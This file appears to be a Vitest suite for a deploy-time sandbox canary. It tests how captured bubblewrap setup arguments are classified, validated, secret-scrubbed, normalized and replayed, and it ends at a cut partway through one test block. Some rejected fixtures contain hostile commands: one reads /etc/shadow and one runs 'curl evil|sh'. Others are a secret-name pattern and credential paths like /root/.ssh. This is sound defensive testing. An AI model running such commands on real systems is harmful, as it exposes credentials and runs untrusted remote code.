import { readFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

// PR2 (#5875 item 1) — faithful sandbox canary, REPLAY-side logic (deploy-time).
// Per ADR-079 the deploy-time canary is creds-free/network-free/deterministic:
// it replays the SDK-captured bwrap SETUP argv inside the running canary
// container and classifies the exit. These are the pure, LLM-free assertions
// (the plan's "no LLM in the assertion path" requirement) — the model-turn
// CAPTURE path is exercised only by PR3's CI gate.
import {
  argvSecretRejection,
  assessCaptureOutcome,
  buildBwrapInvocation,
  BWRAP_BIND_SRC_OPTS,
  BWRAP_ONE_ARG_PATH,
  CANARY_BRIDGE_SPAWN_PLACEHOLDER,
  CANARY_TRANSCRIPTS_PLACEHOLDER,
  CANARY_SEED_ADMIN_PLACEHOLDER,
  CANARY_CLI_STATE_PLACEHOLDER,
  CANARY_C4_STAGING_PLACEHOLDER,
  CANARY_EMPTY_PLACEHOLDER,
  CANARY_WS_PLACEHOLDER,
  classifyOuterWrapReplayVerdict,
  hasUnsubstitutedPlaceholder,
  isDeterministicConstPath,
  classifyFdCensusProbe,
  classifyProcMaskProbe,
  classifyForkProbe,
  classifyUnixdenyFilterProbe,
  classifyBaseAfUnixControlProbe,
  classifyReplayVerdict,
  classifyUsernsDenyProbe,
  computeCanaryPaths,
  countFdValuedOptions,
  FD_CENSUS_BASELINE,
  normalizeCapturedArgv,
  outerWrapChdirTarget,
  parseShimSetupArgv,
  selectSandboxSetupArgv,
  substituteCanonicalArgv,
  substituteOuterRoot,
  runHardeningProbes,
  validateFixture,
  validateOuterWrapFixture,
} from "../scripts/sandbox-canary.mjs";

const MJS_PATH = fileURLToPath(
  new URL("../scripts/sandbox-canary.mjs", import.meta.url),
);

describe("classifyReplayVerdict — exit-code classification (false-rollback prevention)", () => {
  it("bwrap exit 0 ⇒ pass", () => {
    expect(classifyReplayVerdict({ bwrapExitCode: 0, bwrapStderr: "" })).toEqual({
      verdict: "pass",
      reason: "ok",
    });
  });

  it('bwrap stderr "Operation not permitted" ⇒ sandbox_broken (the #5873 shape)', () => {
    const v = classifyReplayVerdict({
      bwrapExitCode: 1,
      bwrapStderr:
        "bwrap: setting up uid map: Operation not permitted",
    });
    expect(v.verdict).toBe("sandbox_broken");
  });

  it("bwrap spawn ENOENT ⇒ canary_infra_error (do NOT roll back)", () => {
    const v = classifyReplayVerdict({
      bwrapExitCode: null,
      bwrapStderr: "",
      spawnErrorCode: "ENOENT",
    });
    expect(v.verdict).toBe("canary_infra_error");
  });

  it("bwrap-shim: marker (exit 65) ⇒ sandbox_broken bwrap_shim_refused — our shim's refusal is deterministic breakage, not infra flake", () => {
    // Without this row a deleted branch degrades every shim refusal to
    // bwrap_exit_65 → canary_infra_error → a fleet-wide spawn outage pages
    // nobody.
    expect(
      classifyReplayVerdict({
        bwrapExitCode: 65,
        bwrapStderr: "bwrap-shim: seccomp artifact not readable: /app/infra/bwrap-userns-clone3-deny.bpf",
      }),
    ).toMatchObject({ verdict: "sandbox_broken", reason: "bwrap_shim_refused" });
    // #10032 (agent-native W2): the refusal's `detail` carries the first
    // bwrap-shim: line so deploy-state/Sentry can tell the ~10 refusal
    // classes apart — a flat reason is a no-SSH blind spot.
    expect(
      classifyReplayVerdict({
        bwrapExitCode: 65,
        bwrapStderr:
          "bwrap-shim: command-side /proc/self/fd/9 resolves to a deleted path — no viable re-home rung\nbwrap-shim: second line ignored",
      }),
    ).toMatchObject({
      detail:
        "bwrap-shim: command-side /proc/self/fd/9 resolves to a deleted path — no viable re-home rung",
    });
  });

  it("ambiguous non-zero bwrap exit (no EPERM signature) ⇒ canary_infra_error, not sandbox_broken", () => {
    // Conservative: only a bwrap EPERM signature rolls back once blocking.
    // Any other non-zero (OOM, transient, unknown) must NOT be read as a
    // broken sandbox — that is the #4941 false-rollback class.
    const v = classifyReplayVerdict({
      bwrapExitCode: 137,
      bwrapStderr: "Killed",
    });
    expect(v.verdict).toBe("canary_infra_error");
  });
});

describe("validateFixture — captured-argv fixture contract", () => {
  it('uncaptured sentinel ⇒ status "uncaptured" (dark-launch before PR3 capture)', () => {
    const f = validateFixture({ status: "uncaptured" });
    expect(f.status).toBe("uncaptured");
  });

  it("valid captured fixture returns setup argv + prepDirs", () => {
    const f = validateFixture({
      sdkVersion: "0.3.197",
      sdkPackage: "@anthropic-ai/claude-agent-sdk",
      workspacePath: "/workspaces/.sandbox-canary",
      prepDirs: ["/workspaces/.sandbox-canary"],
      bwrapSetupArgv: ["--new-session", "--unshare-user", "--unshare-pid"],
    });
    expect(f.status).toBe("captured");
    expect(f.bwrapSetupArgv).toEqual([
      "--new-session",
      "--unshare-user",
      "--unshare-pid",
    ]);
    expect(f.prepDirs).toEqual(["/workspaces/.sandbox-canary"]);
  });

  it("malformed fixture (bwrapSetupArgv not an array) throws", () => {
    expect(() =>
      validateFixture({ bwrapSetupArgv: "not-an-array" }),
    ).toThrow();
  });

  it("empty captured argv is rejected (empty-green guard)", () => {
    // An empty argv fixture would make bwrap succeed trivially — the
    // empty-fixture false-green class the CTO flagged (constraint #6).
    expect(() =>
      validateFixture({ bwrapSetupArgv: [], prepDirs: [] }),
    ).toThrow();
  });
});

describe("buildBwrapInvocation — replays SETUP argv + '-- true' only", () => {
  it("appends the '-- true' no-op command, never a captured command", () => {
    const { cmd, args } = buildBwrapInvocation({
      status: "captured",
      bwrapSetupArgv: ["--new-session", "--unshare-user"],
      prepDirs: ["/workspaces/.sandbox-canary"],
    });
    expect(cmd).toBe("bwrap");
    expect(args).toEqual(["--new-session", "--unshare-user", "--", "true"]);
  });

  it("rejects a fixture whose setup argv already contains a bare '--' separator (defensive)", () => {
    expect(() =>
      buildBwrapInvocation({
        status: "captured",
        bwrapSetupArgv: ["--new-session", "--", "cat", "/etc/shadow"],
        prepDirs: [],
      }),
    ).toThrow();
  });

  it("rejects a fixture whose argv[0] is a bare command, not a bwrap option (sanity filter)", () => {
    // bwrap treats the first non-option token as the COMMAND — a real setup
    // argv always begins with an option. This is a cheap filter, not the
    // security boundary (that is the committed + baked + --verify fixture path).
    expect(() =>
      buildBwrapInvocation({
        status: "captured",
        bwrapSetupArgv: ["/bin/sh", "-c", "curl evil|sh"],
        prepDirs: [],
      }),
    ).toThrow();
  });
});

// ---------------------------------------------------------------------------
// PR3 (#5913 / ADR-079 deferral B) — CAPTURE-side pure logic (LLM-free).
// The model turn only decides WHETHER the SDK builds+spawns bwrap; these pure
// functions decide what the fixture asserts, so the LLM stays out of the
// assertion path (learning 2026-04-19-llm-sdk-security-tests-need-deterministic).
// ---------------------------------------------------------------------------

describe("parseShimSetupArgv — split the shim argv at the first '--'", () => {
  it("returns the prefix before the first '--' (the bwrap SETUP argv)", () => {
    expect(
      parseShimSetupArgv([
        "--new-session",
        "--unshare-user",
        "--unshare-pid",
        "--",
        "true",
      ]),
    ).toEqual(["--new-session", "--unshare-user", "--unshare-pid"]);
  });

  it("splits at the FIRST '--' only (a later '--' stays in the command tail)", () => {
    expect(
      parseShimSetupArgv(["--new-session", "--", "sh", "-c", "echo --"]),
    ).toEqual(["--new-session"]);
  });

  it("returns the whole argv when there is no '--' separator", () => {
    expect(parseShimSetupArgv(["--new-session", "--unshare-user"])).toEqual([
      "--new-session",
      "--unshare-user",
    ]);
  });

  it("returns an empty array when '--' is first (no setup options)", () => {
    expect(parseShimSetupArgv(["--", "true"])).toEqual([]);
  });
});

describe("computeCanaryPaths — pure, IO-free, deterministic zero-sibling path set", () => {
  it("maps a fixed base to a stable {root, ownWorkspacePath, prepDirs} set", () => {
    const a = computeCanaryPaths("/fixed/base");
    const b = computeCanaryPaths("/fixed/base");
    // Byte-identical across calls (no mktemp randomness) — the property that
    // makes the captured argv byte-reproducible for --verify.
    expect(a).toEqual(b);
    expect(a.root).toBe("/fixed/base/soleur-sandbox-canary");
    expect(a.ownWorkspacePath.startsWith(a.root + "/")).toBe(true);
    // The own workspace is the ONLY entry under root (zero siblings) so the
    // captured restore set is deterministic — under the constant parent deny
    // (#5862) the covering `--tmpfs <root>` is a fixed literal either way.
    expect(a.prepDirs).toContain(a.ownWorkspacePath);
  });

  it("does not touch the filesystem (pure) — an absent base still returns paths", () => {
    // A path under a directory that does not exist must not throw (no realpath,
    // no mkdir in the pure tier).
    const p = computeCanaryPaths("/nonexistent-canary-base-xyz");
    expect(p.ownWorkspacePath).toContain("/nonexistent-canary-base-xyz/");
  });
});

describe("selectSandboxSetupArgv — pick the --unshare-user spawn among multiple", () => {
  it("selects the invocation carrying --unshare-user (the sandbox SETUP spawn)", () => {
    const invocations = [
      ["--version"], // an SDK probe spawn, no userns
      ["--new-session", "--unshare-user", "--unshare-pid"],
    ];
    expect(selectSandboxSetupArgv(invocations)).toEqual([
      "--new-session",
      "--unshare-user",
      "--unshare-pid",
    ]);
  });

  it("returns the single invocation when only one was recorded", () => {
    expect(
      selectSandboxSetupArgv([["--new-session", "--unshare-user"]]),
    ).toEqual(["--new-session", "--unshare-user"]);
  });

  it("returns null when no invocation carries --unshare-user", () => {
    expect(selectSandboxSetupArgv([["--version"], ["--help"]])).toBeNull();
  });

  it("returns null when no invocations were recorded", () => {
    expect(selectSandboxSetupArgv([])).toBeNull();
  });
});

describe("assessCaptureOutcome — LLM-free retry-loop decision", () => {
  it("captured=true for a valid non-empty --unshare-* argv", () => {
    const r = assessCaptureOutcome({
      captureFilePresent: true,
      setupArgv: ["--new-session", "--unshare-user", "--unshare-pid"],
    });
    expect(r.captured).toBe(true);
  });

  it("captured=false (no_tool_call) when the shim never recorded a bwrap spawn", () => {
    const r = assessCaptureOutcome({ captureFilePresent: false, setupArgv: null });
    expect(r.captured).toBe(false);
    expect(r.reason).toBe("capture_no_bwrap:no_tool_call");
  });

  it("captured=false when the argv is present but carries no --unshare-* token", () => {
    const r = assessCaptureOutcome({
      captureFilePresent: true,
      setupArgv: ["--new-session", "--die-with-parent"],
    });
    expect(r.captured).toBe(false);
    expect(r.reason).toContain("capture_no_bwrap");
  });

  it("captured=false for an empty argv (reuses validateFixture's empty-green guard)", () => {
    const r = assessCaptureOutcome({ captureFilePresent: true, setupArgv: [] });
    expect(r.captured).toBe(false);
  });

  it("captured=false when a token is not a string", () => {
    const r = assessCaptureOutcome({
      captureFilePresent: true,
      setupArgv: ["--unshare-user", 42],
    });
    expect(r.captured).toBe(false);
  });
});

describe("argvSecretRejection — secret-scrub before writing the image-baked fixture", () => {
  // Split across concatenation so no contiguous `sk-ant-oat01-…`-shaped literal
  // exists in source (avoids tripping gitleaks / GitHub push protection —
  // cq-test-fixtures-synthesized-only + the split-fixture learning). The runtime
  // value keeps the redactor-matching shape.
  const KEY = "sk-ant-" + "oat01-" + "NOTAREALKEY000000000000";

  it("returns null (accept) for a clean setup argv", () => {
    expect(
      argvSecretRejection(
        ["--new-session", "--unshare-user", "--setenv", "PATH", "/usr/bin"],
        KEY,
      ),
    ).toBeNull();
  });

  it("rejects when a token contains the literal API key value", () => {
    expect(
      argvSecretRejection(
        ["--new-session", `--setenv`, "FOO", `prefix-${KEY}-suffix`],
        KEY,
      ),
    ).not.toBeNull();
  });

  it("rejects a --setenv whose NAME matches /KEY|TOKEN|SECRET|PASSWORD/i", () => {
    expect(
      argvSecretRejection(
        ["--unshare-user", "--setenv", "ANTHROPIC_API_KEY", "whatever"],
        KEY,
      ),
    ).not.toBeNull();
    expect(
      argvSecretRejection(
        ["--unshare-user", "--setenv", "github_token", "x"],
        KEY,
      ),
    ).not.toBeNull();
  });

  it("does not reject a benign --setenv NAME (PATH, HOME, LANG)", () => {
    expect(
      argvSecretRejection(
        ["--setenv", "PATH", "/usr/bin", "--setenv", "HOME", "/root"],
        KEY,
      ),
    ).toBeNull();
  });

  it("tolerates an empty/undefined key value (no literal match), still checks NAME", () => {
    expect(argvSecretRejection(["--setenv", "PATH", "/usr/bin"], "")).toBeNull();
    expect(
      argvSecretRejection(["--setenv", "MY_SECRET", "x"], ""),
    ).not.toBeNull();
  });

  it("checkSetenvNames:false skips the NAME rule (raw-argv pass), still catches literal VALUE", () => {
    // The SDK always forwards a benign secret-shaped env var (CLOUDSDK_PROXY_PASSWORD)
    // that projection DROPS — rejecting on it in the RAW argv would block every
    // capture. The raw pass checks only the literal secret value.
    expect(
      argvSecretRejection(
        ["--setenv", "CLOUDSDK_PROXY_PASSWORD", ""],
        KEY,
        { checkSetenvNames: false },
      ),
    ).toBeNull();
    expect(
      argvSecretRejection(
        ["--setenv", "FOO", KEY],
        KEY,
        { checkSetenvNames: false },
      ),
    ).not.toBeNull();
  });
});

describe("normalizeCapturedArgv — canonical projection (ADR-079 amend / CTO Option A)", () => {
  const WS = "/tmp/soleur-sandbox-canary/00000000-0000-4000-8000-0000000000a1";
  // A faithful slice of the real 0.3.197 SDK argv (empirically captured #5913).
  const RAW = [
    "--new-session",
    "--die-with-parent",
    "--unshare-net",
    "--bind",
    "/tmp/claude-http-4d00bdd60f15d924.sock",
    "/tmp/claude-http-4d00bdd60f15d924.sock",
    "--setenv",
    "CLOUDSDK_PROXY_PASSWORD",
    "secretval",
    "--setenv",
    "PATH",
    "/usr/bin",
    "--ro-bind",
    "/",
    "/",
    "--bind",
    "/home/jean/.npm/_logs",
    "/home/jean/.npm/_logs",
    "--bind",
    WS,
    WS,
    "--tmpfs",
    "/proc",
    "--ro-bind",
    "/tmp/claude-empty-Lrt1F7",
    `${WS}/.claude`,
    "--ro-bind",
    "/dev/null",
    `${WS}/.gitconfig`,
    "--dev",
    "/dev",
    "--unshare-pid",
    "--unshare-user",
    "--bind",
    "/proc",
    "/proc",
  ];

  it("drops all --setenv (env-forwarding, secret-shaped names) and counts them", () => {
    const { bwrapSetupArgv, dropped } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    expect(bwrapSetupArgv).not.toContain("--setenv");
    expect(bwrapSetupArgv).not.toContain("CLOUDSDK_PROXY_PASSWORD");
    expect(dropped.setenv).toBe(2);
  });

  it("drops the random proxy socket bind and the host-specific bind", () => {
    const { bwrapSetupArgv, dropped } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    expect(bwrapSetupArgv.join(" ")).not.toContain("claude-http-");
    expect(bwrapSetupArgv.join(" ")).not.toContain("/home/jean/.npm");
    expect(dropped.randomSocket).toBe(1);
    expect(dropped.hostBind).toBe(1);
  });

  it("normalizes the ws root to ${CANARY_WS} and the random-empty src to ${CANARY_EMPTY}", () => {
    const { bwrapSetupArgv, dropped } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    // own-workspace bind normalized
    expect(bwrapSetupArgv).toContain(CANARY_WS_PLACEHOLDER);
    expect(bwrapSetupArgv.join(" ")).toContain(`${CANARY_WS_PLACEHOLDER}/.claude`);
    // random empty src normalized to the placeholder, deterministic dst kept
    expect(bwrapSetupArgv).toContain(CANARY_EMPTY_PLACEHOLDER);
    expect(bwrapSetupArgv.join(" ")).not.toContain("claude-empty-");
    expect(dropped.randomEmptyDirBind).toBe(1);
  });

  it("keeps the full --unshare-* multiset (the #5849 split-unshare discriminator)", () => {
    const { bwrapSetupArgv } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    expect(bwrapSetupArgv).toContain("--unshare-user");
    expect(bwrapSetupArgv).toContain("--unshare-pid");
    expect(bwrapSetupArgv).toContain("--unshare-net");
  });

  it("keeps deterministic-const binds (/, /dev/null, /proc) and structural flags", () => {
    const { bwrapSetupArgv } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    const s = bwrapSetupArgv.join(" ");
    expect(s).toContain("--ro-bind / /");
    expect(s).toContain(`--ro-bind /dev/null ${CANARY_WS_PLACEHOLDER}/.gitconfig`);
    expect(s).toContain("--bind /proc /proc");
    expect(s).toContain("--tmpfs /proc");
    expect(s).toContain("--dev /dev");
    expect(bwrapSetupArgv[0]).toBe("--new-session");
  });

  it("is byte-deterministic: two projections of the same raw argv are identical", () => {
    const a = normalizeCapturedArgv(RAW, { wsRoot: WS });
    const b = normalizeCapturedArgv(RAW, { wsRoot: WS });
    expect(a.bwrapSetupArgv).toEqual(b.bwrapSetupArgv);
    expect(a.prepDirs).toEqual(b.prepDirs);
  });

  it("prepDirs are placeholder dirs to mkdir at replay (ws root + empty dir)", () => {
    const { prepDirs } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    expect(prepDirs).toContain(CANARY_WS_PLACEHOLDER);
    expect(prepDirs).toContain(CANARY_EMPTY_PLACEHOLDER);
  });

  it("throws on an unrecognized bwrap option (SDK argv shape changed → fail loud)", () => {
    expect(() =>
      normalizeCapturedArgv(["--new-session", "--frobnicate", "x"], { wsRoot: WS }),
    ).toThrow(/unrecognized/i);
  });

  it("produces an argv buildBwrapInvocation accepts after substitution", () => {
    const { bwrapSetupArgv, prepDirs } = normalizeCapturedArgv(RAW, { wsRoot: WS });
    const sub = substituteCanonicalArgv(bwrapSetupArgv, {
      ws: "/replay/ws",
      empty: "/replay/empty",
    });
    // no placeholder survives substitution
    expect(sub.join(" ")).not.toContain("${CANARY");
    const { cmd, args } = buildBwrapInvocation({
      status: "captured",
      bwrapSetupArgv: sub,
      prepDirs,
    });
    expect(cmd).toBe("bwrap");
    expect(args[args.length - 1]).toBe("true");
  });
});

describe("substituteCanonicalArgv — replay-time placeholder substitution", () => {
  it("replaces ${CANARY_WS} and ${CANARY_EMPTY} in every token", () => {
    const out = substituteCanonicalArgv(
      ["--bind", CANARY_WS_PLACEHOLDER, `${CANARY_WS_PLACEHOLDER}/.claude`, "--ro-bind", CANARY_EMPTY_PLACEHOLDER, `${CANARY_WS_PLACEHOLDER}/x`],
      { ws: "/w", empty: "/e" },
    );
    expect(out).toEqual(["--bind", "/w", "/w/.claude", "--ro-bind", "/e", "/w/x"]);
  });
});

describe("source contract — imports the SDK config, does not re-specify options", () => {
  const src = readFileSync(MJS_PATH, "utf8");

  it("references buildAgentSandboxConfig from agent-runner-sandbox-config (capture faithfulness)", () => {
    expect(src).toMatch(/agent-runner-sandbox-config/);
    expect(src).toMatch(/buildAgentSandboxConfig/);
  });

  it("imports the SDK config LAZILY (dynamic import) so the replay path stays pure", () => {
    // A top-level static import would drag the config's heavy static graph
    // (logger, etc.) into the creds-free replay path. The config import must
    // live inside the capture function via `await import(...)`.
    expect(src).toMatch(/await import\(/);
    expect(src).not.toMatch(
      /^import\s+\{[^}]*buildAgentSandboxConfig[^}]*\}\s+from/m,
    );
  });

  it("does not hand-author a bwrap argv literal (the #4932 trap)", () => {
    // The setup argv must come from the captured fixture, never a literal in
    // the script. Guard against a re-introduced hand-rolled `--unshare-*` list.
    expect(src).not.toMatch(/const\s+\w*[Aa]rgv\w*\s*=\s*\[\s*["']--unshare/);
  });
});

// #8623 — the C4 re-render staging root is a server-private denyRead entry;
// ADR-079 amendment "server-private deny roots are placeholdered".
describe("C4 staging root placeholder (#8623)", () => {
  const WS = "/tmp/soleur-sandbox-canary/00000000-0000-4000-8000-0000000000a1";
  const C4 = "/tmp/soleur-canary-c4-AbC123";
  const RAW = ["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc", "--tmpfs", C4];

  it("maps the staging root (and subpaths) to ${CANARY_C4_STAGING} and adds it to prepDirs", () => {
    const { bwrapSetupArgv, prepDirs } = normalizeCapturedArgv([...RAW, "--tmpfs", `${C4}/sub`], {
      wsRoot: WS,
      c4StagingRoot: C4,
    });
    expect(bwrapSetupArgv).toContain(CANARY_C4_STAGING_PLACEHOLDER);
    expect(bwrapSetupArgv).toContain(`${CANARY_C4_STAGING_PLACEHOLDER}/sub`);
    expect(bwrapSetupArgv.some((t: string) => t.includes(C4))).toBe(false);
    expect(prepDirs).toContain(CANARY_C4_STAGING_PLACEHOLDER);
  });

  it("refuses to project a literal capture-host HOME path into the fixture", () => {
    for (const bad of ["/root/.cache/soleur-c4-render", "/home/soleur/.cache/soleur-c4-render"]) {
      expect(() =>
        normalizeCapturedArgv(["--ro-bind", "/", "/", "--tmpfs", bad], { wsRoot: WS }),
      ).toThrow(/host_path/);
    }
  });

  it("substitutes all three placeholders, and flags any that survive", () => {
    const argv = [CANARY_WS_PLACEHOLDER, CANARY_EMPTY_PLACEHOLDER, `${CANARY_C4_STAGING_PLACEHOLDER}/x`];
    const out = substituteCanonicalArgv(argv, { ws: "/w", empty: "/e", c4Staging: "/c" });
    expect(out).toEqual(["/w", "/e", "/c/x"]);
    expect(hasUnsubstitutedPlaceholder(out)).toBe(false);
    expect(hasUnsubstitutedPlaceholder(substituteCanonicalArgv(argv, { ws: "/w", empty: "/e" }))).toBe(true);
    expect(hasUnsubstitutedPlaceholder(["${CANARY_FUTURE}"])).toBe(true);
  });

  it("the COMMITTED fixture carries the staging-root deny exactly once, placeholdered, with no host paths", () => {
    const fx = JSON.parse(
      readFileSync(fileURLToPath(new URL("../infra/sandbox-canary-argv.json", import.meta.url)), "utf8"),
    ) as { bwrapSetupArgv: string[]; prepDirs: string[] };
    const argv = fx.bwrapSetupArgv;
    expect(argv.some((t) => /^\/(root|home)(\/|$)/.test(t))).toBe(false);
    const tmpfsC4 = argv.filter((t, i) => t === CANARY_C4_STAGING_PLACEHOLDER && argv[i - 1] === "--tmpfs");
    expect(tmpfsC4).toHaveLength(1);
    const known = [CANARY_WS_PLACEHOLDER, CANARY_EMPTY_PLACEHOLDER, CANARY_C4_STAGING_PLACEHOLDER, CANARY_BRIDGE_SPAWN_PLACEHOLDER, CANARY_TRANSCRIPTS_PLACEHOLDER, CANARY_SEED_ADMIN_PLACEHOLDER, CANARY_CLI_STATE_PLACEHOLDER];
    for (const t of [...argv, ...fx.prepDirs]) {
      for (const m of t.match(/\$\{CANARY_[A-Z0-9_]*\}/g) ?? []) expect(known).toContain(m);
    }
    expect(fx.prepDirs).toContain(CANARY_C4_STAGING_PLACEHOLDER);
  });
});

// #10445 — the session-transcript dir (`$HOME/.claude/projects`) is added to denyRead for every
// session, and is HOME-based, so the host_path census needs a capture-computed placeholder.
describe("transcripts placeholder (#10445)", () => {
  const WS = "/tmp/soleur-sandbox-canary/00000000-0000-4000-8000-0000000000a1";
  const TR = "/root/.claude/projects";
  const RAW = ["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc", "--tmpfs", TR];

  it("maps the transcripts root to ${CANARY_TRANSCRIPTS} and adds it to prepDirs", () => {
    const { bwrapSetupArgv, prepDirs } = normalizeCapturedArgv(RAW, { wsRoot: WS, transcriptsRoot: TR });
    expect(bwrapSetupArgv).toContain(CANARY_TRANSCRIPTS_PLACEHOLDER);
    expect(bwrapSetupArgv.some((t: string) => t.includes(TR))).toBe(false);
    expect(prepDirs).toContain(CANARY_TRANSCRIPTS_PLACEHOLDER);
  });

  it("does NOT add the placeholder to prepDirs when the argv never references it", () => {
    const { prepDirs } = normalizeCapturedArgv(["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc"], {
      wsRoot: WS,
      transcriptsRoot: TR,
    });
    expect(prepDirs).not.toContain(CANARY_TRANSCRIPTS_PLACEHOLDER);
  });

  it("still throws host_path when transcriptsRoot is NOT supplied (fail-loud), and on look-alike HOME paths when it is", () => {
    expect(() => normalizeCapturedArgv(RAW, { wsRoot: WS })).toThrow(/host_path/);
    for (const bad of ["/root/.ssh", `${TR}-evil`, `${TR}x`]) {
      expect(
        () => normalizeCapturedArgv(["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", bad], { wsRoot: WS, transcriptsRoot: TR }),
        `expected host_path throw for '${bad}'`,
      ).toThrow(/host_path/);
    }
  });

  it("substituteCanonicalArgv replaces the placeholder at replay and leaves none behind", () => {
    const out = substituteCanonicalArgv(["--tmpfs", CANARY_TRANSCRIPTS_PLACEHOLDER], {
      ws: "/w",
      empty: "/e",
      transcripts: "/t",
    });
    expect(out).toEqual(["--tmpfs", "/t"]);
    expect(hasUnsubstitutedPlaceholder(out)).toBe(false);
  });
});

// #12026 — claude-code 2.1.311 / SDK 0.3.311 and later (2.1.354 / 0.3.354 measured 2026-12-25) covers the config-dir `seed-admin` (default `$HOME/.claude/seed-admin`) with a --tmpfs in every per-command argv.
describe("seed-admin placeholder (#12026)", () => {
  const WS = "/tmp/soleur-sandbox-canary/00000000-0000-4000-8000-0000000000a1";
  const SA = "/root/.claude/seed-admin";
  const RAW = ["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc", "--tmpfs", SA];

  it("the committed fixture carries ${CANARY_SEED_ADMIN} and every placeholder in it is substituted by the replay's seven roots", () => {
    const fixture = JSON.parse(
      readFileSync(fileURLToPath(new URL("../infra/sandbox-canary-argv.json", import.meta.url)), "utf8"),
    ) as { bwrapSetupArgv: string[] };
    expect(fixture.bwrapSetupArgv, "the regenerated fixture must name the seed-admin root by placeholder").toContain("${CANARY_SEED_ADMIN}");
    const sub = substituteCanonicalArgv(fixture.bwrapSetupArgv, {
      ws: "/r/ws", empty: "/r/empty", c4Staging: "/r/c4", bridgeSpawn: "/r/bs", transcripts: "/r/tr", seedAdmin: "/r/sa", cliState: "/r/cs",
    });
    expect(hasUnsubstitutedPlaceholder(sub), "a fixture placeholder has no replay root").toBe(false);
    expect(sub).toContain("/r/sa");
  });

  it("maps the seed-admin root to ${CANARY_SEED_ADMIN} and adds it to prepDirs", () => {
    const { bwrapSetupArgv, prepDirs } = normalizeCapturedArgv(RAW, { wsRoot: WS, seedAdminRoot: SA });
    expect(bwrapSetupArgv).toContain(CANARY_SEED_ADMIN_PLACEHOLDER);
    expect(bwrapSetupArgv.some((t: string) => t.includes(SA))).toBe(false);
    expect(prepDirs).toContain(CANARY_SEED_ADMIN_PLACEHOLDER);
  });

  it("does NOT add the placeholder to prepDirs when the argv never references it", () => {
    const { prepDirs } = normalizeCapturedArgv(["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc"], {
      wsRoot: WS,
      seedAdminRoot: SA,
    });
    expect(prepDirs).not.toContain(CANARY_SEED_ADMIN_PLACEHOLDER);
  });

  it("still throws host_path when seedAdminRoot is NOT supplied (fail-loud), and on look-alike HOME paths when it is", () => {
    expect(() => normalizeCapturedArgv(RAW, { wsRoot: WS })).toThrow(/host_path/);
    for (const bad of ["/root/.ssh", `${SA}-evil`, `${SA}x`]) {
      expect(
        () => normalizeCapturedArgv(["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", bad], { wsRoot: WS, seedAdminRoot: SA }),
        `expected host_path throw for '${bad}'`,
      ).toThrow(/host_path/);
    }
  });

  it("substituteCanonicalArgv replaces the placeholder at replay and leaves none behind", () => {
    const out = substituteCanonicalArgv(["--tmpfs", CANARY_SEED_ADMIN_PLACEHOLDER], { ws: "/w", empty: "/e", seedAdmin: "/s" });
    expect(out).toEqual(["--tmpfs", "/s"]);
    expect(hasUnsubstitutedPlaceholder(out)).toBe(false);
    // Without the substitution arg the token survives and is flagged (a replay that forgot it would hand bwrap a literal path).
    expect(hasUnsubstitutedPlaceholder(substituteCanonicalArgv(["--tmpfs", CANARY_SEED_ADMIN_PLACEHOLDER], { ws: "/w", empty: "/e" }))).toBe(true);
  });
});

// #14551: 2.1.354 / 0.3.354 also covers `daemon` and `file-history` of the config dir with a --tmpfs each.
describe("CLI state placeholder (#14551)", () => {
  const WS = "/tmp/soleur-sandbox-canary/00000000-0000-4000-8000-0000000000a1";
  const CONFIG = "/root/.claude";
  const cover = (...dirs: string[]) => ["--ro-bind", "/", "/", "--bind", WS, WS, "--tmpfs", "/proc", ...dirs.flatMap((d) => ["--tmpfs", d])];

  it("the committed fixture covers both directories", () => {
    const fixture = JSON.parse(
      readFileSync(fileURLToPath(new URL("../infra/sandbox-canary-argv.json", import.meta.url)), "utf8"),
    ) as { bwrapSetupArgv: string[]; prepDirs: string[] };
    for (const d of ["daemon", "file-history"]) {
      const at = fixture.bwrapSetupArgv.indexOf(`${CANARY_CLI_STATE_PLACEHOLDER}/${d}`);
      expect(fixture.bwrapSetupArgv[at - 1], d).toBe("--tmpfs");
      expect(fixture.prepDirs, d).toContain(`${CANARY_CLI_STATE_PLACEHOLDER}/${d}`);
    }
  });

  it("maps each directory and prepares only the ones that the call mounts", () => {
    const { bwrapSetupArgv, prepDirs } = normalizeCapturedArgv(cover(`${CONFIG}/file-history`), { wsRoot: WS, cliStateRoot: CONFIG });
    expect(bwrapSetupArgv.slice(-2)).toEqual(["--tmpfs", `${CANARY_CLI_STATE_PLACEHOLDER}/file-history`]);
    expect(prepDirs.filter((d: string) => d.startsWith(CANARY_CLI_STATE_PLACEHOLDER))).toEqual([`${CANARY_CLI_STATE_PLACEHOLDER}/file-history`]);
  });

  it("throws on any other path of the config dir, on a look-alike, and without the root", () => {
    for (const bad of [CONFIG, `${CONFIG}/new-state`, `${CONFIG}/daemon-evil`, `${CONFIG}/.credentials.json`]) {
      expect(() => normalizeCapturedArgv(cover(bad), { wsRoot: WS, cliStateRoot: CONFIG }), bad).toThrow(/host_path/);
    }
    expect(() => normalizeCapturedArgv(cover(`${CONFIG}/daemon`), { wsRoot: WS })).toThrow(/host_path/);
  });

  it("is replaced at replay, and flagged when the replay forgets it", () => {
    const argv = ["--tmpfs", `${CANARY_CLI_STATE_PLACEHOLDER}/daemon`];
    expect(substituteCanonicalArgv(argv, { ws: "/w", empty: "/e", cliState: "/c" })).toEqual(["--tmpfs", "/c/daemon"]);
    expect(hasUnsubstitutedPlaceholder(substituteCanonicalArgv(argv, { ws: "/w", empty: "/e" }))).toBe(true);
  });
});

// #9614/#9618 — the SDK-internal bridge-spawn dir is HOME-derived
// (`join(homedir(), ".claude", "bridge-spawn")` in the bundled CLI, no env
// override); ADR-079 2026-10-06 amendment: SDK-internal HOME-derived dirs are
// placeholdered via a capture-computed root.
describe("bridge-spawn placeholder (#9614/#9618)", () => {
